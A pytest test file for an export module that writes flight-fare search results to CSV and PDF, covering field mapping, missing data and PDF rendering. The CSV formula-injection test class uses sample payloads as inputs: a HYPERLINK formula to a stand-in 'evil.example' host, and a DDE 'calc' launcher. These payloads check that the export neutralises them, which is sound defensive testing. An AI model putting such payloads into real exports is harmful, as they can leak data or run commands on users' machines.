"""Unit tests for export.py — render_csv and render_pdf.

Follows strict TDD: tests were written before the implementation module exists.
All tests are offline and deterministic.
"""
import csv
import io
import pytest


# ---------------------------------------------------------------------------
# Shared fixture: a hand-crafted run_search-shaped result dict
# ---------------------------------------------------------------------------

def _make_result():
    """Build a minimal but representative run_search output dict."""
    return {
        "origin": "YYZ",
        "adults": 2,
        "child_ages": [5, 8],
        "families": 1,
        "dep_dates": ["2026-12-12", "2026-12-19"],
        "ret_dates": ["2027-01-04", "2027-01-11"],
        "recommendation": "Best value is Shanghai at CA$8,000.",
        "providers": ["travelpayouts"],
        "results": [
            {
                "city": "Shanghai",
                "iata": "PVG",
                "grid": [
                    # dep 2026-12-12
                    [
                        {
                            "dep": "2026-12-12", "ret": "2027-01-04",
                            "cheapest_cad": 8000, "stops": 1,
                            "duration_min": 875,
                            "nonstop_cad": 8500, "nonstop_duration_min": 600,
                            "chosen": "cheapest", "chosen_stops": 1,
                            "chosen_cad": 8000, "chosen_duration_min": 875,
                            "airlines": ["Air Canada", "ANA"],
                            "layovers": [{"iata": "NRT", "duration_min": 80}],
                            "source": "travelpayouts",
                            "book": "https://www.aviasales.com/link1",
                        },
                        {
                            "dep": "2026-12-12", "ret": "2027-01-11",
                            "cheapest_cad": None, "stops": None,
                            "nonstop_cad": None, "chosen": "cheapest",
                            "chosen_cad": None,  # no-data cell
                            "source": "no-data",
                            "book": "https://www.kayak.com/fallback",
                        },
                    ],
                    # dep 2026-12-19
                    [
                        {
                            "dep": "2026-12-19", "ret": "2027-01-04",
                            "cheapest_cad": 9000, "stops": 0,
                            "duration_min": 700,
                            "nonstop_cad": 9000, "nonstop_duration_min": 700,
                            "chosen": "nonstop", "chosen_stops": 0,
                            "chosen_cad": 9000, "chosen_duration_min": 700,
                            "source": "travelpayouts",
                            "book": "https://www.aviasales.com/link2",
                        },
                        {
                            "dep": "2026-12-19", "ret": "2027-01-11",
                            "cheapest_cad": 7500, "stops": 2,
                            "nonstop_cad": None, "chosen": "cheapest",
                            "chosen_cad": 7500,
                            "source": "travelpayouts",
                            "book": "https://www.aviasales.com/link3",
                        },
                    ],
                ],
                "best": {
                    "dep": "2026-12-19", "ret": "2027-01-11",
                    "cheapest_cad": 7500, "chosen_cad": 7500,
                    "chosen": "cheapest", "stops": 2, "chosen_stops": 2,
                    "duration_min": 950, "chosen_duration_min": 950,
                    "airlines": ["Air Canada", "ANA"],
                    "chosen_airlines": ["Air Canada", "ANA"],
                    "chosen_layovers": [{"iata": "NRT", "duration_min": 80}],
                    "source": "travelpayouts",
                },
            },
            {
                "city": "Beijing",
                "iata": "PEK",
                "grid": [
                    [
                        {
                            "dep": "2026-12-12", "ret": "2027-01-04",
                            "cheapest_cad": 7800, "stops": 1,
                            "nonstop_cad": None, "chosen": "cheapest",
                            "chosen_cad": 7800,
                            "source": "travelpayouts",
                            "book": "https://www.aviasales.com/link4",
                        },
                    ],
                ],
                "best": {
                    "dep": "2026-12-12", "ret": "2027-01-04",
                    "cheapest_cad": 7800, "chosen_cad": 7800,
                    "chosen": "cheapest", "stops": 1, "chosen_stops": 1,
                    "duration_min": 820, "chosen_duration_min": 820,
                    "source": "travelpayouts",
                },
            },
        ],
    }


def _make_empty_result():
    """run_search output with no priceable cells at all."""
    return {
        "origin": "YYZ",
        "adults": 2,
        "child_ages": [],
        "families": 1,
        "dep_dates": ["2026-12-12"],
        "ret_dates": ["2027-01-04"],
        "recommendation": "No priceable options found.",
        "providers": [],
        "results": [
            {
                "city": "Nowhere",
                "iata": "XXX",
                "grid": [
                    [
                        {
                            "dep": "2026-12-12", "ret": "2027-01-04",
                            "cheapest_cad": None, "stops": None,
                            "nonstop_cad": None, "chosen": "cheapest",
                            "chosen_cad": None,
                            "source": "no-data",
                            "book": "https://www.kayak.com/fallback",
                        }
                    ]
                ],
                "best": None,
            }
        ],
    }


# ---------------------------------------------------------------------------
# render_csv tests
# ---------------------------------------------------------------------------

class TestRenderCsv:
    def test_imports_without_error(self):
        import export  # noqa: F401

    def test_returns_string(self):
        from export import render_csv
        out = render_csv(_make_result())
        assert isinstance(out, str)

    def test_header_row_exact_columns(self):
        from export import render_csv
        out = render_csv(_make_result())
        reader = csv.reader(io.StringIO(out))
        header = next(reader)
        assert header == [
            "city", "iata", "dep_date", "ret_date",
            "cheapest_cad", "stops", "duration_min",
            "nonstop_cad", "nonstop_duration_min",
            "chosen", "chosen_cad", "chosen_stops", "chosen_duration_min",
            "airlines", "layovers", "source", "book",
        ]

    def test_data_rows_count(self):
        """2 cities × 2×2 grid + 1 city × 1×1 grid = 4 + 1 = 5 data rows."""
        from export import render_csv
        out = render_csv(_make_result())
        rows = list(csv.reader(io.StringIO(out)))
        # 1 header + 5 data rows
        assert len(rows) == 6

    def test_data_row_field_mapping(self):
        from export import render_csv
        out = render_csv(_make_result())
        rows = list(csv.reader(io.StringIO(out)))
        # First data row: Shanghai, dep 2026-12-12, ret 2027-01-04
        row = rows[1]
        assert row[0] == "Shanghai"   # city
        assert row[1] == "PVG"        # iata
        assert row[2] == "2026-12-12" # dep_date
        assert row[3] == "2027-01-04" # ret_date
        assert row[4] == "8000"       # cheapest_cad
        assert row[5] == "1"          # stops
        assert row[6] == "875"        # duration_min (cheapest itinerary)
        assert row[7] == "8500"       # nonstop_cad
        assert row[8] == "600"        # nonstop_duration_min (nonstop itinerary)
        assert row[9] == "cheapest"   # chosen
        assert row[10] == "8000"      # chosen_cad
        assert row[11] == "1"         # chosen_stops (== stops, cheapest chosen)
        assert row[12] == "875"       # chosen_duration_min (== duration_min here)
        assert row[13] == "Air Canada, ANA"  # airlines (joined)
        assert row[14] == "NRT 1h20m"        # layovers (compact)
        assert row[15] == "travelpayouts" # source
        assert row[16] == "https://www.aviasales.com/link1"  # book

    def test_no_data_cell_renders_empty_strings_not_crash(self):
        """A cell with cheapest_cad=None must render empty strings, never crash."""
        from export import render_csv
        out = render_csv(_make_result())
        rows = list(csv.reader(io.StringIO(out)))
        # Second data row: Shanghai, dep 2026-12-12, ret 2027-01-11 (no-data)
        row = rows[2]
        assert row[0] == "Shanghai"
        assert row[2] == "2026-12-12"
        assert row[3] == "2027-01-11"
        assert row[4] == ""    # cheapest_cad is None → empty
        assert row[6] == ""    # duration_min is None → empty
        assert row[8] == ""    # nonstop_duration_min is None → empty
        assert row[10] == ""   # chosen_cad is None → empty
        assert row[11] == ""   # chosen_stops is None → empty
        assert row[12] == ""   # chosen_duration_min is None → empty
        assert row[13] == ""   # airlines absent → empty
        assert row[14] == ""   # layovers absent → empty

    def test_airlines_layovers_helpers(self):
        from export import _fmt_airlines, _fmt_layovers, _fmt_layover_dur
        assert _fmt_airlines(None) == ""
        assert _fmt_airlines([]) == ""
        assert _fmt_airlines(["AC", "NH"]) == "AC, NH"
        assert _fmt_layovers(None) == ""
        assert _fmt_layovers([]) == ""
        assert _fmt_layovers(
            [{"iata": "PEK", "duration_min": 80},
             {"iata": "NRT", "duration_min": None},
             {"iata": None, "duration_min": 30}]) == "PEK 1h20m, NRT, ? 0h30m"
        assert _fmt_layover_dur(None) == ""
        assert _fmt_layover_dur("bad") == ""
        assert _fmt_layover_dur(80) == "1h20m"

    def test_nonstop_chosen_cell(self):
        from export import render_csv
        out = render_csv(_make_result())
        rows = list(csv.reader(io.StringIO(out)))
        # Third data row: Shanghai, dep 2026-12-19, ret 2027-01-04 (nonstop)
        row = rows[3]
        assert row[9] == "nonstop"
        assert row[10] == "9000"     # chosen_cad
        assert row[5] == "0"         # stops
        assert row[7] == "9000"      # nonstop_cad
        assert row[8] == "700"       # nonstop_duration_min
        assert row[11] == "0"        # chosen_stops (0 for nonstop)
        assert row[12] == "700"      # chosen_duration_min (== nonstop here)

    def test_empty_results_still_produces_header(self):
        from export import render_csv
        out = render_csv(_make_empty_result())
        rows = list(csv.reader(io.StringIO(out)))
        assert len(rows) >= 1
        assert rows[0][0] == "city"

    def test_empty_results_no_data_cell_does_not_crash(self):
        """An all-empty result dict must not crash render_csv."""
        from export import render_csv
        out = render_csv(_make_empty_result())
        assert isinstance(out, str)

    def test_fully_empty_result_dict(self):
        """Passing {} must not raise — renders only the header."""
        from export import render_csv
        out = render_csv({})
        rows = list(csv.reader(io.StringIO(out)))
        assert rows[0][0] == "city"  # still has header


# ---------------------------------------------------------------------------
# render_pdf tests
# ---------------------------------------------------------------------------

class TestRenderPdf:
    def test_returns_bytes(self):
        from export import render_pdf
        out = render_pdf(_make_result())
        assert isinstance(out, bytes)

    def test_fmt_dur_helper(self):
        from export import _fmt_dur
        assert _fmt_dur(875) == "14h 35m"
        assert _fmt_dur(0) == "0h 0m"
        assert _fmt_dur(None) == ""
        # non-numeric / unparseable → "" (never crashes)
        assert _fmt_dur("nope") == ""
        assert _fmt_dur(object()) == ""

    def test_starts_with_pdf_magic(self):
        from export import render_pdf
        out = render_pdf(_make_result())
        assert out[:4] == b"%PDF"

    def test_empty_results_does_not_crash(self):
        from export import render_pdf
        out = render_pdf(_make_empty_result())
        assert isinstance(out, bytes)
        assert out[:4] == b"%PDF"

    def test_fully_empty_dict_does_not_crash(self):
        from export import render_pdf
        out = render_pdf({})
        assert isinstance(out, bytes)
        assert out[:4] == b"%PDF"

    def test_pdf_size_is_non_trivial(self):
        """PDF should be more than a 100-byte stub."""
        from export import render_pdf
        out = render_pdf(_make_result())
        assert len(out) > 100

    def test_city_with_empty_grid_does_not_crash(self):
        """A city result with grid=[] must not crash render_pdf."""
        from export import render_pdf
        result = {
            "origin": "YYZ",
            "adults": 2,
            "child_ages": [],
            "families": 1,
            "dep_dates": [],
            "ret_dates": [],
            "recommendation": "Test",
            "providers": [],
            "results": [
                {
                    "city": "Nowhere",
                    "iata": "XXX",
                    "grid": [],   # empty grid — exercises the `if not grid` branch
                    "best": None,
                }
            ],
        }
        out = render_pdf(result)
        assert isinstance(out, bytes)
        assert out[:4] == b"%PDF"

    def test_pdf_includes_duration_text(self):
        """The PDF must render total flight duration (e.g. '14h 35m') somewhere.

        fpdf2 deflates content streams, so decompress them and assert the
        human-readable duration appears (the Shanghai cell has duration_min=875).
        """
        import re
        import zlib
        from export import render_pdf
        out = render_pdf(_make_result())
        blob = b""
        for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", out, re.S):
            try:
                blob += zlib.decompress(m.group(1))
            except Exception:
                pass
        assert b"14h 35m" in blob

    def test_pdf_best_summary_uses_chosen_stops(self):
        """The 'Best:' summary must pair the CHOSEN stop count with its duration —
        a nonstop best renders '(nonstop, ...)' / '(0 stops...)', never the
        cheapest itinerary's stop count (codex P2: no 'nonstop (1 stop,...)')."""
        import re
        import zlib
        from export import render_pdf
        result = _make_result()
        # Make the first city's best a nonstop whose cheapest line had 2 stops.
        result["results"][0]["best"] = {
            "dep": "2026-12-19", "ret": "2027-01-04",
            "cheapest_cad": 9000, "chosen_cad": 9000,
            "chosen": "nonstop", "stops": 2, "chosen_stops": 0,
            "duration_min": 875, "chosen_duration_min": 700,
            "source": "travelpayouts",
        }
        out = render_pdf(result)
        blob = b""
        for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", out, re.S):
            try:
                blob += zlib.decompress(m.group(1))
            except Exception:
                pass
        # PDF escapes '(' as '\\('; the summary pairs the chosen 'nonstop' label
        # (chosen_stops==0) with the nonstop's 11h 40m duration.
        assert rb"nonstop \(nonstop, 11h 40m\)" in blob
        assert b"2 stop" not in blob         # the cheapest fare's count must not leak

    def test_pdf_best_summary_includes_airlines_and_layovers(self):
        """The 'Best:' summary must include the airline(s) and a 'via ...' layover
        summary when the best cell carries them (Shanghai best has Air Canada/ANA
        and a NRT 80-min connection)."""
        import re
        import zlib
        from export import render_pdf
        out = render_pdf(_make_result())
        blob = b""
        for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", out, re.S):
            try:
                blob += zlib.decompress(m.group(1))
            except Exception:
                pass
        assert b"Air Canada, ANA" in blob
        assert b"via NRT 1h20m" in blob

    def test_pdf_best_summary_uses_chosen_airlines_for_nonstop(self):
        """A nonstop-chosen best renders the NONSTOP itinerary's carriers
        (chosen_airlines), never the cheapest connecting fare's airlines (codex P2)."""
        import re
        import zlib
        from export import render_pdf
        result = _make_result()
        result["results"][0]["best"] = {
            "dep": "2026-12-19", "ret": "2027-01-04",
            "cheapest_cad": 9000, "chosen_cad": 9000,
            "chosen": "nonstop", "stops": 1, "chosen_stops": 0,
            "duration_min": 875, "chosen_duration_min": 700,
            "airlines": ["Air Canada"], "chosen_airlines": ["WestJet"],
            "chosen_layovers": [],
            "source": "travelpayouts",
        }
        out = render_pdf(result)
        blob = b""
        for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", out, re.S):
            try:
                blob += zlib.decompress(m.group(1))
            except Exception:
                pass
        assert b"WestJet" in blob          # the nonstop pick's carrier
        assert b"Air Canada" not in blob   # cheapest connecting carrier must not leak

    def test_non_latin1_city_does_not_crash(self):
        """Non-Latin-1 city names (e.g. 'Łódź', '東京') must not raise.

        fpdf2's built-in Helvetica is Latin-1 only; all PDF text is sanitized
        so unsupported characters become '?' rather than crashing.
        """
        from export import render_pdf
        result = _make_result()
        result["results"][0]["city"] = "Łódź"
        result["results"][1]["city"] = "東京"
        out = render_pdf(result)
        assert isinstance(out, bytes)
        assert out[:4] == b"%PDF"


# ---------------------------------------------------------------------------
# CSV formula-injection neutralization (codereview fix, CWE-1236)
# ---------------------------------------------------------------------------

class TestCsvFormulaInjection:
    def _one_cell_result(self, city, cell_overrides=None):
        cell = {
            "dep": "2026-12-12", "ret": "2027-01-04",
            "cheapest_cad": 100, "stops": 1, "duration_min": 875,
            "nonstop_cad": None, "chosen": "cheapest", "chosen_cad": 100,
            "chosen_stops": 1, "chosen_duration_min": 875,
            "airlines": ["Air Canada"], "layovers": [],
            "source": "test", "book": "https://example.com/book",
        }
        cell.update(cell_overrides or {})
        return {"results": [{"city": city, "iata": "PVG", "grid": [[cell]]}]}

    def _rows(self, result):
        import csv as _csv
        import io as _io
        from export import render_csv
        return list(_csv.reader(_io.StringIO(render_csv(result))))

    def test_city_formula_neutralized(self):
        """A client-controlled city like =HYPERLINK(...) must not open as an
        executing formula in Excel/Sheets — it gets the standard ' prefix."""
        payload = '=HYPERLINK("http://evil.example/?leak","open")'
        rows = self._rows(self._one_cell_result(payload))
        assert rows[1][0] == "'" + payload

    def test_all_trigger_chars_neutralized(self):
        for ch in ("=", "+", "-", "@", "\t"):
            payload = ch + "cmd"
            rows = self._rows(self._one_cell_result(payload))
            assert rows[1][0] == "'" + payload, repr(ch)

    def test_provider_fields_neutralized(self):
        """airlines/book/source come from provider responses — same sink."""
        rows = self._rows(self._one_cell_result("Shanghai", {
            "airlines": ["=2+5|' /C calc'!A0"],
            "book": "@evil",
        }))
        header = rows[0]
        row = rows[1]
        assert row[header.index("airlines")].startswith("'=")
        assert row[header.index("book")] == "'@evil"

    def test_normal_fields_unchanged(self):
        rows = self._rows(self._one_cell_result("Shanghai"))
        row = rows[1]
        assert row[0] == "Shanghai"
        assert row[1] == "PVG"
        assert row[2] == "2026-12-12"
        assert row[4] == "100"
        assert row[16] == "https://example.com/book"


# ---------------------------------------------------------------------------
# PDF fixes: zero-price best line + jagged-grid clamping (codereview fixes)
# ---------------------------------------------------------------------------

class TestPdfEdgeCases:
    @staticmethod
    def _pdf_text(out):
        import re
        import zlib
        blob = b""
        for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", out, re.S):
            try:
                blob += zlib.decompress(m.group(1))
            except Exception:
                pass
        return blob

    def test_zero_price_best_renders_as_fare_not_no_options(self):
        """chosen_cad == 0 is a real (if odd) price: the summary must render it,
        not claim 'no priceable options' (the old truthiness bug)."""
        from export import render_pdf
        result = {
            "origin": "YYZ", "adults": 2, "child_ages": [], "families": 1,
            "results": [{
                "city": "Shanghai", "iata": "PVG",
                "best": {"dep": "2026-12-12", "ret": "2027-01-04",
                         "chosen_cad": 0, "chosen": "cheapest",
                         "chosen_stops": 0},
                "grid": [],
            }],
        }
        blob = self._pdf_text(render_pdf(result))
        assert b"no priceable options" not in blob
        assert b"Best: CA$0" in blob

    def test_jagged_grid_rows_clamped_to_header_width(self):
        """A row longer than grid[0] must not draw past the header's columns
        (the header width comes from grid[0] only); shorter rows are padded."""
        from export import render_pdf

        def cell(dep, ret, price):
            return {"dep": dep, "ret": ret, "cheapest_cad": price,
                    "chosen": "cheapest", "chosen_cad": price, "chosen_stops": 0,
                    "source": "t"}

        result = {
            "origin": "YYZ", "adults": 2, "child_ages": [], "families": 1,
            "results": [{
                "city": "Shanghai", "iata": "PVG", "best": None,
                "grid": [
                    [cell("2026-12-12", "2027-01-04", 100)],
                    # longer than grid[0]: the 77777 overflow cell must be clamped
                    [cell("2026-12-13", "2027-01-04", 200),
                     cell("2026-12-13", "2027-01-05", 77777)],
                    [],  # shorter row: padded, must not crash
                ],
            }],
        }
        out = render_pdf(result)
        assert out[:4] == b"%PDF"
        blob = self._pdf_text(out)
        assert b"CA$200" in blob       # in-bounds cell rendered
        assert b"77,777" not in blob   # overflow cell clamped away
